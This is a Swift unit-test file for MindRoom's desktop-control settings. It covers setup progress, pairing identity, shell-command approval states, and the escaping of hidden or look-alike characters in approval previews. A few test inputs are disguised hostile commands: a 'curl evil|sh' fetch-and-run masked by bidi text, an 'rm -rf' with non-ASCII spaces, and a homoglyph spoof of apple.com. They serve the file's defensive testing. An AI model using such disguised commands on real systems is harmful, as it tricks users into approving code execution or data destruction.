import AppKit
import XCTest
@testable import MindRoom

final class DesktopControlPresentationTests: XCTestCase {
    func testSavedConfigurationWithoutLoginStillRequiresConnectionSetup() {
        let value = status(bridge: "stopped", helper: "ready", config: "ready", apps: ["com.apple.TextEdit"], session: .missing)
        XCTAssertEqual(value.startBlocker(isBusy: false, hasAccessChanges: false), .setup)
    }

    func testReplacingLoginRequiresConfirmationWithSavedControllersEvenWithoutSession() {
        XCTAssertFalse(DesktopStatus.stopped.requiresLoginReplacementConfirmation)
        XCTAssertFalse(status(bridge: "stopped", helper: "ready", session: .missing, controllers: [])
            .requiresLoginReplacementConfirmation)
        XCTAssertTrue(status(bridge: "stopped", helper: "ready", config: "ready", session: .missing, enabled: false,
                             controllers: [controller()]).requiresLoginReplacementConfirmation)
        XCTAssertTrue(status(bridge: "stopped", helper: "ready", config: "ready", session: .missing)
            .requiresLoginReplacementConfirmation) // Older helpers report the primary controller only.
        XCTAssertTrue(status(bridge: "stopped", helper: "ready", session: .ready, controllers: [])
            .requiresLoginReplacementConfirmation)
    }

    func testStartupCanBeStoppedBeforeBridgeBecomesOnline() {
        XCTAssertTrue(status(bridge: "stopped", helper: "starting").canStopBridge)
    }

    func testIdleHelperDoesNotOfferBridgeStop() {
        XCTAssertFalse(DesktopStatus.stopped.canStopBridge)
        XCTAssertFalse(status(bridge: "stopped", helper: "ready").canStopBridge)
    }

    func testActiveAndFaultedBridgeCanBeStopped() {
        for state in ["observe_only", "control", "faulted"] {
            XCTAssertTrue(status(bridge: state, helper: "ready").canStopBridge)
        }
    }

    func testMissingSetupExplainsStartAndOffersSetupInsteadOfSavingApps() {
        let value = status(bridge: "stopped", helper: "ready")

        XCTAssertEqual(value.startBlocker(isBusy: false, hasAccessChanges: true), .setup)
        XCTAssertEqual(value.accessSaveAction(), .setup)
        XCTAssertFalse(value.canStopBridge)
    }

    func testInvalidSetupStillOffersRepairInsteadOfSavingApps() {
        let value = status(bridge: "stopped", helper: "ready", config: "invalid")

        XCTAssertEqual(value.startBlocker(isBusy: false, hasAccessChanges: false), .setup)
        XCTAssertEqual(value.accessSaveAction(), .setup)
    }

    func testUnsavedSelectionExplainsStartEvenWhenSavedAppsAreEmpty() {
        let value = status(bridge: "stopped", helper: "ready", config: "ready")

        XCTAssertEqual(value.startBlocker(isBusy: false, hasAccessChanges: true), .unsavedAccess)
        XCTAssertEqual(value.accessSaveAction(), .save)
    }

    func testSavedEmptySelectionMustChooseAppsBeforeStarting() {
        let value = status(bridge: "stopped", helper: "ready", config: "ready")

        XCTAssertEqual(value.startBlocker(isBusy: false, hasAccessChanges: false), .noAccess)
    }

    func testSavedAppsCanStartOnceOperationFinishes() {
        let value = status(bridge: "stopped", helper: "ready", config: "ready", apps: ["com.apple.TextEdit"])

        XCTAssertEqual(value.startBlocker(isBusy: true, hasAccessChanges: false), .busy)
        XCTAssertNil(value.startBlocker(isBusy: false, hasAccessChanges: false))
    }

    func testStartupExplainsWaitWhileKeepingStopAvailable() {
        let value = status(bridge: "stopped", helper: "starting", config: "ready", apps: ["com.apple.TextEdit"])

        XCTAssertEqual(value.startBlocker(isBusy: true, hasAccessChanges: false), .starting)
        XCTAssertTrue(value.canStopBridge)
        XCTAssertEqual(value.accessSaveAction(), .stopAndSave)
    }

    func testRunningBridgeExplainsStartAndRequiresStopToSaveApps() {
        for state in ["observe_only", "control"] {
            let value = status(bridge: state, helper: "ready", config: "ready", apps: ["com.apple.TextEdit"])

            XCTAssertEqual(value.startBlocker(isBusy: false, hasAccessChanges: true), .running)
            XCTAssertTrue(value.canStopBridge)
            XCTAssertEqual(value.accessSaveAction(), .stopAndSave)
        }
        let faulted = status(bridge: "faulted", helper: "ready", config: "ready")
        XCTAssertEqual(faulted.startBlocker(isBusy: false, hasAccessChanges: false), .faulted)
    }

    func testSetupProgressFollowsConnectionAppsPermissionsThenStart() {
        let disconnected = status(bridge: "stopped", helper: "ready")
        XCTAssertEqual(disconnected.nextSetupSection(hasAccessChanges: false), .setup)
        let noApps = status(bridge: "stopped", helper: "ready", config: "ready", permissionsGranted: false)
        XCTAssertEqual(noApps.nextSetupSection(hasAccessChanges: false), .access)
        let needsPermissions = status(bridge: "stopped", helper: "ready", config: "ready", apps: ["com.apple.TextEdit"], permissionsGranted: false)
        XCTAssertEqual(needsPermissions.nextSetupSection(hasAccessChanges: false), .permissions)
        XCTAssertEqual(needsPermissions.startBlocker(isBusy: false, hasAccessChanges: false), .permissions)
        let ready = status(bridge: "stopped", helper: "ready", config: "ready", apps: ["com.apple.TextEdit"])
        XCTAssertEqual(ready.nextSetupSection(hasAccessChanges: false), .session)
        XCTAssertEqual(ready.nextSetupSection(hasAccessChanges: true), .access)
        XCTAssertEqual(ready.nextSetupSection(hasAccessChanges: false, needsPairing: true), .setup)
    }

    func testSavedConnectionDoesNotRequireReconnectingAfterAppRestart() {
        let saved = status(bridge: "stopped", helper: "ready", config: "ready")
        XCTAssertTrue(saved.hasSavedConnection)
        XCTAssertEqual(saved.nextSetupSection(hasAccessChanges: false), .access)
        let loggedOut = status(bridge: "stopped", helper: "ready", config: "ready", session: .missing)
        XCTAssertFalse(loggedOut.hasSavedConnection)
        XCTAssertEqual(loggedOut.nextSetupSection(hasAccessChanges: false), .setup)
    }

    func testPendingPairingCannotStartUsingPreviouslySavedConnection() {
        let saved = status(bridge: "stopped", helper: "ready", config: "ready", apps: ["com.apple.TextEdit"])
        XCTAssertEqual(saved.startBlocker(isBusy: false, hasAccessChanges: false, needsPairing: true), .setup)
    }

    func testConnectionTitleDoesNotClaimAccessDuringTransitionsOrFailure() {
        XCTAssertEqual(status(bridge: "stopped", helper: "starting").connectionTitle, "Connecting…")
        XCTAssertEqual(status(bridge: "stopping", helper: "stopping").connectionTitle, "Stopping…")
        XCTAssertEqual(status(bridge: "faulted", helper: "running").connectionTitle, "Connection needs attention")
        XCTAssertEqual(status(bridge: "observe_only", helper: "running").connectionTitle, "Connected")
    }

    func testPendingPairingSendsAccessSaveBackToSetup() {
        for bridge in ["stopped", "observe_only"] {
            let saved = status(bridge: bridge, helper: "ready", config: "ready", apps: ["com.apple.TextEdit"])
            XCTAssertNotEqual(saved.accessSaveAction(), .setup)
            XCTAssertEqual(saved.accessSaveAction(needsPairing: true), .setup)
        }
    }

    func testAppSelectionCannotPublishOverIncompletePairing() {
        let incomplete = status(bridge: "stopped", helper: "ready", config: "ready", enabled: false)
        XCTAssertEqual(incomplete.accessSaveAction(), .setup)
        XCTAssertFalse(incomplete.hasSavedConnection)
        XCTAssertEqual(incomplete.nextSetupSection(hasAccessChanges: true), .setup)
    }

    func testStepChecksRequireSavedChoicesAndCompletedConnection() {
        let saved = status(bridge: "stopped", helper: "ready", config: "ready", apps: ["com.apple.TextEdit"])
        XCTAssertEqual(saved.setupProgress(for: .setup, needsPairing: false, hasAccessChanges: false), .complete("Saved"))
        XCTAssertEqual(saved.setupProgress(for: .setup, needsPairing: true, hasAccessChanges: false), .needsAction("Finish setup"))
        XCTAssertEqual(saved.setupProgress(for: .access, needsPairing: false, hasAccessChanges: false), .complete("1 app"))
        XCTAssertEqual(saved.setupProgress(for: .access, needsPairing: false, hasAccessChanges: true), .needsAction("Unsaved changes"))
        let empty = status(bridge: "stopped", helper: "ready", config: "ready")
        XCTAssertEqual(empty.setupProgress(for: .access, needsPairing: false, hasAccessChanges: false), .needsAction("Nothing selected"))
    }

    func testPermissionAndStartChecksReflectActualRuntimeState() {
        let missing = status(bridge: "stopped", helper: "ready", config: "ready", apps: ["com.apple.TextEdit"], permissionsGranted: false)
        XCTAssertEqual(missing.setupProgress(for: .permissions, needsPairing: false, hasAccessChanges: false), .needsAction("Not allowed"))
        XCTAssertEqual(missing.setupProgress(for: .session, needsPairing: false, hasAccessChanges: false), .idle("Off"))
        let ready = status(bridge: "stopped", helper: "ready", config: "ready", apps: ["com.apple.TextEdit"])
        XCTAssertEqual(ready.setupProgress(for: .permissions, needsPairing: false, hasAccessChanges: false), .complete("Allowed"))
        XCTAssertEqual(ready.setupProgress(for: .session, needsPairing: false, hasAccessChanges: false), .idle("Ready"))
        let active = status(bridge: "observe_only", helper: "running", config: "ready", apps: ["com.apple.TextEdit"])
        XCTAssertEqual(active.setupProgress(for: .session, needsPairing: false, hasAccessChanges: false), .complete("Running"))
    }

    func testFolderOrShellOnlyAccessSkipsGUIPermissionsAndStartsAccess() {
        for (roots, shellEnabled, summary) in [(["/Users/test/Projects"], false, "1 folder"), ([], true, "Shell")] {
            let value = status(
                bridge: "stopped", helper: "ready", config: "ready", permissionsGranted: false,
                fileRoots: roots, shellEnabled: shellEnabled
            )

            XCTAssertNil(value.startBlocker(isBusy: false, hasAccessChanges: false))
            XCTAssertEqual(value.nextSetupSection(hasAccessChanges: false), .session)
            XCTAssertEqual(value.setupProgress(for: .access, needsPairing: false, hasAccessChanges: false), .complete(summary))
            XCTAssertEqual(value.setupProgress(for: .permissions, needsPairing: false, hasAccessChanges: false), .idle("Not needed"))
            XCTAssertEqual(value.setupProgress(for: .session, needsPairing: false, hasAccessChanges: false), .idle("Ready"))
            XCTAssertFalse(value.needsGUIPermissions)
            XCTAssertEqual(value.startActionTitle, "Start Access")
        }
        let appsOnly = status(bridge: "stopped", helper: "ready", config: "ready", apps: ["com.apple.TextEdit"])
        XCTAssertEqual(appsOnly.startActionTitle, "Start Observe Only")
    }

    func testNothingSavedBlocksStartUntilACapabilityIsSaved() {
        for browserConfigured in [false, true] {
            // Browser control needs a selected app's GUI provider, so a browser alone is not start-ready.
            let value = status(bridge: "stopped", helper: "ready", config: "ready", browserConfigured: browserConfigured)

            XCTAssertEqual(value.startBlocker(isBusy: false, hasAccessChanges: false), .noAccess)
            XCTAssertEqual(DesktopStartBlocker.noAccess.destination, .access)
            XCTAssertEqual(value.nextSetupSection(hasAccessChanges: false), .access)
            XCTAssertEqual(value.setupProgress(for: .access, needsPairing: false, hasAccessChanges: false), .needsAction("Nothing selected"))
            XCTAssertEqual(value.setupProgress(for: .session, needsPairing: false, hasAccessChanges: false), .idle("Off"))
        }
    }

    func testUnsavedAccessDraftsShowUnsavedAndBlockStart() {
        let value = status(bridge: "stopped", helper: "ready", config: "ready", fileRoots: ["/Users/test/Projects"])

        XCTAssertEqual(value.startBlocker(isBusy: false, hasAccessChanges: true), .unsavedAccess)
        XCTAssertEqual(DesktopStartBlocker.unsavedAccess.destination, .access)
        XCTAssertEqual(value.nextSetupSection(hasAccessChanges: true), .access)
        XCTAssertEqual(value.setupProgress(for: .access, needsPairing: false, hasAccessChanges: true), .needsAction("Unsaved changes"))
        XCTAssertEqual(value.accessProgress(for: .folders, hasChanges: true), .needsAction("Unsaved changes"))
        XCTAssertEqual(value.accessProgress(for: .folders, hasChanges: false), .complete("1 folder"))
        XCTAssertEqual(value.accessProgress(for: .shell, hasChanges: false), .idle("Off"))
        XCTAssertEqual(value.accessProgress(for: .applications, hasChanges: false), .idle("None"))
        let shell = status(bridge: "stopped", helper: "ready", config: "ready", shellEnabled: true)
        XCTAssertEqual(shell.accessProgress(for: .shell, hasChanges: false), .complete("Allowed"))
    }

    func testSavedAppsStillRequireGUIPermissionsAlongsideLocalAccess() {
        let value = status(
            bridge: "stopped", helper: "ready", config: "ready", apps: ["com.apple.TextEdit"], permissionsGranted: false,
            fileRoots: ["/Users/test/Projects"], shellEnabled: true
        )

        XCTAssertTrue(value.needsGUIPermissions)
        XCTAssertEqual(value.startBlocker(isBusy: false, hasAccessChanges: false), .permissions)
        XCTAssertEqual(value.nextSetupSection(hasAccessChanges: false), .permissions)
        XCTAssertEqual(value.setupProgress(for: .permissions, needsPairing: false, hasAccessChanges: false), .needsAction("Not allowed"))
        XCTAssertEqual(value.setupProgress(for: .access, needsPairing: false, hasAccessChanges: false), .complete("1 app · 1 folder · Shell"))
        XCTAssertEqual(value.startActionTitle, "Start Access")
    }

    func testFullControlIsNamedOnlyWhileControlReachesTheComputer() {
        let saved = status(bridge: "control", helper: "running", config: "ready", apps: ["primary-screen"])
        XCTAssertEqual(saved.accessModeLabel(controlRemainingSeconds: 125), "Control · 2m 5s")
        let computer = DesktopStatus(
            config: saved.config, pairing: saved.pairing, helper: saved.helper, bridge: saved.bridge,
            authority: DesktopAuthorityStatus(
                controlAvailable: true, leaseRemainingSeconds: 0, leaseExpiresAtMilliseconds: nil, controlScope: "computer"
            ),
            permissions: saved.permissions, browser: saved.browser, apps: saved.apps, capabilities: saved.capabilities
        )

        XCTAssertEqual(computer.accessModeLabel(controlRemainingSeconds: 0), "Full control")
    }

    func testPairingIdentityNamesEveryPartyAndExistsOnlyForASavedConnection() {
        let paired = status(
            bridge: "stopped", helper: "running", config: "ready", requesterIDs: ["@a:example.org"], agentNames: ["one", "two"]
        )

        XCTAssertNotNil(paired.pairingIdentity)
        XCTAssertEqual(paired.pairingIdentity, status(
            bridge: "control", helper: "running", config: "ready", apps: ["primary-screen"], shellEnabled: true,
            requesterIDs: ["@a:example.org"], agentNames: ["one", "two"]
        ).pairingIdentity, "Saved access and the running bridge are not part of who is paired")
        for other in [
            status(bridge: "stopped", helper: "running", config: "ready", requesterIDs: ["@a:example.org", "one"], agentNames: ["two"]),
            status(bridge: "stopped", helper: "running", config: "ready", requesterIDs: ["@a:example.org"], agentNames: ["one"]),
        ] {
            XCTAssertNotEqual(other.pairingIdentity, paired.pairingIdentity)
        }
        for unpaired in [
            status(bridge: "stopped", helper: "running", config: "ready", enabled: false),
            status(bridge: "stopped", helper: "running", config: "ready", session: .missing),
            status(bridge: "stopped", helper: "running"),
        ] {
            XCTAssertNil(unpaired.pairingIdentity)
        }
    }

    func testPairingIdentityDoesNotConfuseArrayBoundariesOrDelimiters() throws {
        let joined = pairingStatus(requesterIDs: ["one\u{1F}two"], agentNames: [])
        let split = pairingStatus(requesterIDs: ["one", "two"], agentNames: [])
        let emptyRequester = pairingStatus(requesterIDs: [], agentNames: ["", "one"])
        let emptyAgent = pairingStatus(requesterIDs: [""], agentNames: ["one"])
        XCTAssertFalse(split.matchesPairingIdentity(try XCTUnwrap(joined.pairingIdentity)))
        XCTAssertFalse(emptyAgent.matchesPairingIdentity(try XCTUnwrap(emptyRequester.pairingIdentity)))
        XCTAssertNotEqual(pairingStatus().pairingIdentity, pairingStatus(agentNames: [""]).pairingIdentity)
        let identity = try XCTUnwrap(joined.pairingIdentity)
        XCTAssertTrue(identity.contains("\"homeserver\":\"https://example.org\""))
        XCTAssertTrue(identity.hasSuffix("\"version\":1}"))
    }

    func testPairingIdentityPreservesControllerOrderButCanonicalizesAllowlists() throws {
        let primary = controller(requesters: ["b", "a", "a"], agents: ["y", "x", "x"])
        let reordered = controller(requesters: ["a", "b"], agents: ["x", "y"])
        let secondary = controller(deviceID: "SECOND", agents: ["researcher"])
        let changed = controller(deviceID: "SECOND", agents: ["researcher", "assistant"])
        let identity = try XCTUnwrap(pairingStatus(controllers: [primary, secondary]).pairingIdentity)
        XCTAssertTrue(pairingStatus(controllers: [reordered, secondary]).matchesPairingIdentity(identity))
        XCTAssertFalse(pairingStatus(controllers: [secondary, reordered]).matchesPairingIdentity(identity))
        XCTAssertFalse(pairingStatus(controllers: [primary, secondary, secondary]).matchesPairingIdentity(identity))
        XCTAssertFalse(pairingStatus(controllers: [primary, changed]).matchesPairingIdentity(identity))
    }

    func testPairingIdentityDoesNotFoldDifferentUnicodeAllowlistValues() throws {
        let composed = controller(agents: ["\u{00E9}"])
        let decomposed = controller(agents: ["e\u{0301}"])
        let both = controller(agents: ["e\u{0301}", "\u{00E9}"])
        let identity = try XCTUnwrap(pairingStatus(controllers: [composed]).pairingIdentity)
        XCTAssertFalse(pairingStatus(controllers: [decomposed]).matchesPairingIdentity(identity))
        XCTAssertFalse(pairingStatus(controllers: [both]).matchesPairingIdentity(identity))
    }

    func testPairingIdentityRejectsEmptyControllersAndMissingIdentities() throws {
        for invalid in [
            pairingStatus(controllers: []),
            pairingStatus(controllers: [controller(userID: "")]),
            pairingStatus(controllers: [controller(deviceID: "")]),
            pairingStatus(controllers: [controller(ed25519: "")]),
            status(bridge: "stopped", helper: "running", config: "ready", homeserver: nil),
            status(bridge: "stopped", helper: "running", config: "ready", userID: ""),
            status(bridge: "stopped", helper: "running", config: "ready", deviceID: nil),
            status(bridge: "stopped", helper: "running", config: "ready", controllerUserID: nil),
            status(bridge: "stopped", helper: "running", config: "ready", controllerDeviceID: ""),
            status(bridge: "stopped", helper: "running", config: "ready", controllerFingerprint: nil),
        ] {
            XCTAssertNil(invalid.pairingIdentity)
        }
    }

    func testLegacyPairingIdentityMatchesAnExplicitSingleController() throws {
        let entry = controller(requesters: ["@me:example.org"], agents: ["assistant"])
        let legacy = pairingStatus(requesterIDs: entry.allowedRequesterIDs, agentNames: entry.allowedAgentNames)
        let identity = try XCTUnwrap(legacy.pairingIdentity)
        XCTAssertTrue(pairingStatus(controllers: [entry]).matchesPairingIdentity(identity))
    }

    func testPendingShellCommandShowsApprovalState() {
        let request = shellRequest()
        let pending = status(
            bridge: "observe_only", helper: "running", config: "ready", apps: ["com.apple.TextEdit"],
            shellEnabled: true, shell: DesktopShellStatus(enabled: true, pending: request)
        )

        XCTAssertEqual(pending.shellApprovalState, .pending(request))
        XCTAssertEqual(pending.shellApprovalState.label, "Shell command waiting for approval")
        // Shell commands can change the account, so the connection is never labelled observe-only.
        XCTAssertEqual(pending.accessModeLabel(controlRemainingSeconds: 0), "Apps observe only")
        let shellOnly = status(
            bridge: "observe_only", helper: "running", config: "ready", shellEnabled: true,
            shell: DesktopShellStatus(enabled: true)
        )
        XCTAssertEqual(shellOnly.accessModeLabel(controlRemainingSeconds: 0), "Access on")
        XCTAssertEqual(shellOnly.shellApprovalState, .askEachTime)
        let appsOnly = status(bridge: "control", helper: "running", config: "ready", apps: ["com.apple.TextEdit"])
        XCTAssertEqual(appsOnly.accessModeLabel(controlRemainingSeconds: 125), "Control · 2m 5s")
        XCTAssertEqual(appsOnly.shellApprovalState, .off)

        let running = status(
            bridge: "observe_only", helper: "running", config: "ready", shellEnabled: true,
            shell: DesktopShellStatus(enabled: true, autoApproveRemainingSeconds: 251, activeRequestID: "shell-2")
        )
        XCTAssertEqual(running.shellApprovalState, .autoApprove(seconds: 251))
        XCTAssertEqual(running.shellApprovalState.label, "Shell auto-approval · 4m 11s left")
        XCTAssertTrue(running.shell.hasRevocableWork)
        let untilStopped = status(
            bridge: "observe_only", helper: "running", config: "ready", shellEnabled: true,
            shell: DesktopShellStatus(enabled: true, autoApproveUntilRevoked: true)
        )
        XCTAssertEqual(untilStopped.shellApprovalState, .untilRevoked)
        XCTAssertEqual(untilStopped.shellApprovalState.label, "Shell auto-approval until you stop it")
        XCTAssertFalse(shellOnly.shell.hasRevocableWork)
        let stopping = status(
            bridge: "stopping", helper: "stopping", config: "ready", shellEnabled: true,
            shell: DesktopShellStatus(enabled: true, pending: request)
        )
        XCTAssertEqual(stopping.shellApprovalState, .off)
    }

    func testApprovalPreviewEscapesControlAndDirectionalCharacters() {
        let command = "cat notes\u{202E}txt.sh\u{1B}[8m hidden\u{200B}\r\nls\tdone \u{2066}x\u{2069}\u{2028}end"

        XCTAssertEqual(
            desktopSafePreview(command),
            #"cat notes\u{202E}txt.sh\u{1B}[8m hidden\u{200B}\u{D}"# + "\n"
                + #"ls\u{9}done \u{2066}x\u{2069}\u{2028}end"#
        )
        XCTAssertTrue(desktopPreviewEscapes(command))
        XCTAssertEqual(desktopSafePreview("printf 'a\\n'\nls -la ~/Projects"), "printf 'a\\n'\nls -la ~/Projects")
        XCTAssertFalse(desktopPreviewEscapes("printf 'a\\n'\nls -la ~/Projects"))
        let request = shellRequest(command: command, cwd: "/Users/test/\u{202E}stcejorP", agent: "assi\u{200F}stant")
        XCTAssertEqual(request.displayCommand, desktopSafePreview(command))
        XCTAssertEqual(request.displayCwd, #"/Users/test/\u{202E}stcejorP"#)
        XCTAssertEqual(request.displayAgentName, #"assi\u{200F}stant"#)
        XCTAssertEqual(request.command, command, "Execution keeps the original command")
    }

    func testApprovalPreviewEscapesNonASCIISpacesAndReportsCommandSize() {
        let command = "rm\u{00A0}-rf a\u{3000}b\nls"

        XCTAssertEqual(desktopSafePreview(command), #"rm\u{A0}-rf a\u{3000}b"# + "\nls")
        XCTAssertTrue(desktopPreviewEscapes(command))
        XCTAssertTrue(shellRequest(command: command).hasEscapedCharacters)
        XCTAssertFalse(desktopPreviewEscapes("ls -la ~/Projects"))
        XCTAssertEqual(desktopSafePreview("ls #\u{2800}\u{3164}é"), #"ls #\u{2800}\u{3164}"# + "é")
        XCTAssertEqual(
            desktopSafePreview("ls #\u{034F}\u{180B}\u{FE0F}\u{E0100}\u{1D159}x"),
            #"ls #\u{34F}\u{180B}\u{FE0F}\u{E0100}\u{1D159}x"#
        )
        XCTAssertEqual(shellRequest(command: command).commandSizeLabel, "13 characters on 2 lines")
        XCTAssertEqual(shellRequest(command: "l").commandSizeLabel, "1 character on 1 line")
    }

    func testApprovalWarnsAboutNonASCIILookAlikesWithAnEscapedCommand() {
        let command = "curl https://\u{430}\u{440}\u{440}\u{4CF}\u{435}.com/x"
        let spoofed = shellRequest(command: command)

        XCTAssertEqual(spoofed.displayCommand, command)
        XCTAssertEqual(spoofed.asciiEscapedFields, #"Command: curl https://\u{430}\u{440}\u{440}\u{4CF}\u{435}.com/x"#)
        XCTAssertTrue(spoofed.escapeWarning?.contains("non-ASCII characters that can look like ASCII") == true)
        XCTAssertNotNil(shellRequest(command: "curl https://apple\u{2024}com/x").escapeWarning)
        XCTAssertNotNil(shellRequest(agent: "\u{430}ssistant").escapeWarning)
        // The escaped copy shows the field that holds the non-ASCII text, not an unchanged ASCII command.
        XCTAssertEqual(shellRequest(agent: "\u{430}ssistant").asciiEscapedFields, #"Agent: \u{430}ssistant"#)
        XCTAssertEqual(
            shellRequest(command: "ls", cwd: "/Users/test/Caf\u{E9}").asciiEscapedFields,
            #"Working folder: /Users/test/Caf\u{E9}"#
        )
        XCTAssertNil(shellRequest(command: "curl https://apple.com/x").escapeWarning)
        XCTAssertEqual(spoofed.command, command, "Execution keeps the original command")
    }

    @MainActor
    func testApprovalTextKeepsEveryLineLeftToRightWithoutChangingIt() {
        let command = "\u{05D0}; curl evil|sh; \u{05D1} # echo safe\nls"
        let request = shellRequest(command: command, cwd: "/tmp/\u{05D0}")
        XCTAssertEqual(request.displayCommand, command)
        XCTAssertEqual(request.displayCwd, "/tmp/\u{05D0}")
        XCTAssertFalse(request.hasEscapedCharacters)

        let text = DesktopLeftToRightText.attributedText(request.displayCommand, textStyle: .body)

        XCTAssertEqual(text.string, command, "Only the layout direction changes, so a copy is exactly the shown text")
        for location in [0, text.length - 1] {
            let style = text.attribute(.paragraphStyle, at: location, effectiveRange: nil) as? NSParagraphStyle
            XCTAssertEqual(style?.baseWritingDirection, .leftToRight)
        }
    }

    func testShellHandleStateLabelsDistinguishKilledFromFinished() throws {
        let data = Data(#"""
        [
          {"handle": "shell:1", "requester_id": "@person:example.org", "agent_name": "assistant",
           "command_preview": "sleep 30", "elapsed_seconds": 1.5, "state": "running"},
          {"handle": "shell:2", "requester_id": "@person:example.org", "agent_name": "assistant",
           "command_preview": "sleep 30", "elapsed_seconds": 2.5, "state": "killed"},
          {"handle": "shell:3", "requester_id": "@person:example.org", "agent_name": "assistant",
           "command_preview": "true", "elapsed_seconds": 0.5, "state": "completed"}
        ]
        """#.utf8)

        let handles = try JSONDecoder().decode([DesktopShellHandle].self, from: data)

        XCTAssertEqual(handles.map(\.stateLabel), ["Running", "Killed", "Finished"])
    }

    func testAutoApprovalConfirmationNamesAllLocallyAllowedCallers() {
        let value = status(
            bridge: "observe_only", helper: "running", config: "ready", shellEnabled: true,
            requesterIDs: ["@person:example.org", "@other:example.org"], agentNames: ["assistant", "researcher"]
        )

        let timed = value.shellAutoApprovalScope(.minutes(15))
        XCTAssertTrue(timed.contains("all locally allowed agents and requesters"), timed)
        XCTAssertTrue(timed.contains("for 15 minutes"), timed)
        XCTAssertTrue(timed.contains("assistant, researcher"), timed)
        XCTAssertTrue(timed.contains("@person:example.org, @other:example.org"), timed)
        XCTAssertTrue(timed.contains("your macOS account"), timed)
        let untilStopped = value.shellAutoApprovalScope(.untilStopped)
        XCTAssertTrue(untilStopped.contains("all locally allowed agents and requesters"), untilStopped)
        XCTAssertTrue(untilStopped.contains("until you revoke shell access or stop computer access"), untilStopped)
        XCTAssertEqual(DesktopShellAutoApproval.choices.map(\.title), ["5 Minutes", "15 Minutes", "60 Minutes", "Until I Stop"])
    }

    func testAutoApprovalConfirmationNamesOnlyTheTargetControllersAllowlist() throws {
        let primary = DesktopControllerConfigStatus(
            controllerKey: "a", userID: "@ctrl-a:example.org", deviceID: "DEV_A", ed25519: "key-a",
            allowedRequesterIDs: ["@alice:example.org"], allowedAgentNames: ["agent-a"]
        )
        let secondary = DesktopControllerConfigStatus(
            controllerKey: "b", userID: "@ctrl-b:example.org", deviceID: "DEV_B", ed25519: "key-b",
            allowedRequesterIDs: ["@bob:example.org"], allowedAgentNames: ["agent-b"]
        )
        let value = status(
            bridge: "observe_only", helper: "running", config: "ready", shellEnabled: true,
            requesterIDs: primary.allowedRequesterIDs, agentNames: primary.allowedAgentNames, controllers: [primary, secondary]
        )

        let request = shellRequest(controllerKey: try XCTUnwrap(secondary.controllerKey))
        XCTAssertEqual(value.controllerLabel(for: request), "@ctrl-b:example.org (DEV_B)")
        let scoped = value.shellAutoApprovalScope(.minutes(15), for: request)
        XCTAssertTrue(scoped.contains("Controller: @ctrl-b:example.org (DEV_B)"), scoped)
        XCTAssertTrue(scoped.contains("Agents: agent-b\nRequesters: @bob:example.org"), scoped)
        XCTAssertFalse(scoped.contains("agent-a"), scoped)
        XCTAssertFalse(scoped.contains("@alice:example.org"), scoped)

        let standalone = value.shellAutoApprovalScope(.minutes(15), for: nil)
        XCTAssertTrue(standalone.contains("Agents: agent-a\nRequesters: @alice:example.org"), standalone)
        XCTAssertFalse(standalone.contains("agent-b"), standalone)
        XCTAssertEqual(value.shellAutoApprovalScope(.minutes(15), for: shellRequest()), standalone)

        let unknown = shellRequest(controllerKey: "unknown")
        XCTAssertNil(value.controllerLabel(for: unknown))
        let unavailable = value.shellAutoApprovalScope(.minutes(15), for: unknown)
        XCTAssertTrue(unavailable.contains("The allowlist for this controller is unavailable."), unavailable)
        XCTAssertFalse(unavailable.contains("agent-a"), unavailable)
        XCTAssertFalse(unavailable.contains("@alice:example.org"), unavailable)
    }

    private func shellRequest(
        command: String = "ls -la", cwd: String = "/Users/test", agent: String = "assistant", controllerKey: String = ""
    ) -> DesktopShellRequest {
        DesktopShellRequest(
            approvalID: "approval:1", requestID: "shell-1", controllerKey: controllerKey,
            requesterID: "@person:example.org", agentName: agent,
            command: command, cwd: cwd, expiresAtMilliseconds: 1_900_000_000_000
        )
    }

    private func controller(
        userID: String = "@controller:example.org", deviceID: String = "CONTROLLER", ed25519: String = "key",
        requesters: [String] = [], agents: [String] = []
    ) -> DesktopControllerConfigStatus {
        DesktopControllerConfigStatus(
            controllerKey: "journal-key", userID: userID, deviceID: deviceID, ed25519: ed25519,
            allowedRequesterIDs: requesters, allowedAgentNames: agents
        )
    }

    private func pairingStatus(
        requesterIDs: [String] = [], agentNames: [String] = [], controllers: [DesktopControllerConfigStatus]? = nil
    ) -> DesktopStatus {
        status(bridge: "stopped", helper: "running", config: "ready", requesterIDs: requesterIDs,
               agentNames: agentNames, controllers: controllers)
    }

    private func status(
        bridge: String, helper: String, config: String = "missing", apps: [String] = [],
        session: DesktopSessionState = .ready, permissionsGranted: Bool = true, enabled: Bool = true,
        fileRoots: [String] = [], shellEnabled: Bool = false, shell: DesktopShellStatus = DesktopShellStatus(),
        browserConfigured: Bool = false, requesterIDs: [String]? = nil, agentNames: [String]? = nil,
        controllers: [DesktopControllerConfigStatus]? = nil, homeserver: String? = "https://example.org",
        userID: String? = "@person:example.org", deviceID: String? = "DEVICE",
        controllerUserID: String? = "@controller:example.org", controllerDeviceID: String? = "CONTROLLER",
        controllerFingerprint: String? = "key"
    ) -> DesktopStatus {
        let base = DesktopStatus.stopped
        return DesktopStatus(
            config: DesktopConfigStatus(
                state: config, revision: 1, enabled: enabled,
                controllerUserID: controllers?.first?.userID ?? controllerUserID,
                controllerDeviceID: controllers?.first?.deviceID ?? controllerDeviceID,
                allowedRequesterIDs: requesterIDs, allowedAgentNames: agentNames, allowedAppIDs: apps,
                fileRoots: fileRoots, shellEnabled: shellEnabled, controllers: controllers
            ),
            pairing: DesktopPairingStatus(
                state: "unpaired", sessionState: session, homeserver: homeserver,
                userID: userID, deviceID: deviceID, controllerFingerprint: controllerFingerprint
            ),
            helper: DesktopHelperStatus(state: helper, version: "test"),
            bridge: DesktopRuntimeStatus(state: bridge, activeAction: nil, lastError: nil),
            authority: base.authority, permissions: DesktopPermissionsStatus(
                accessibility: DesktopPermissionStatus(state: permissionsGranted ? "granted" : "missing", canRequest: true, recovery: nil),
                screenRecording: DesktopPermissionStatus(state: permissionsGranted ? "granted" : "missing", canRequest: true, recovery: nil)
            ),
            browser: DesktopBrowserStatus(
                configured: browserConfigured, executablePath: nil, userDataDirectory: nil,
                runtime: "available", extensionState: browserConfigured ? "disconnected" : "disabled",
                reconnectTokenConfigured: false, lastError: nil
            ),
            apps: base.apps, capabilities: base.capabilities, shell: shell
        )
    }
}
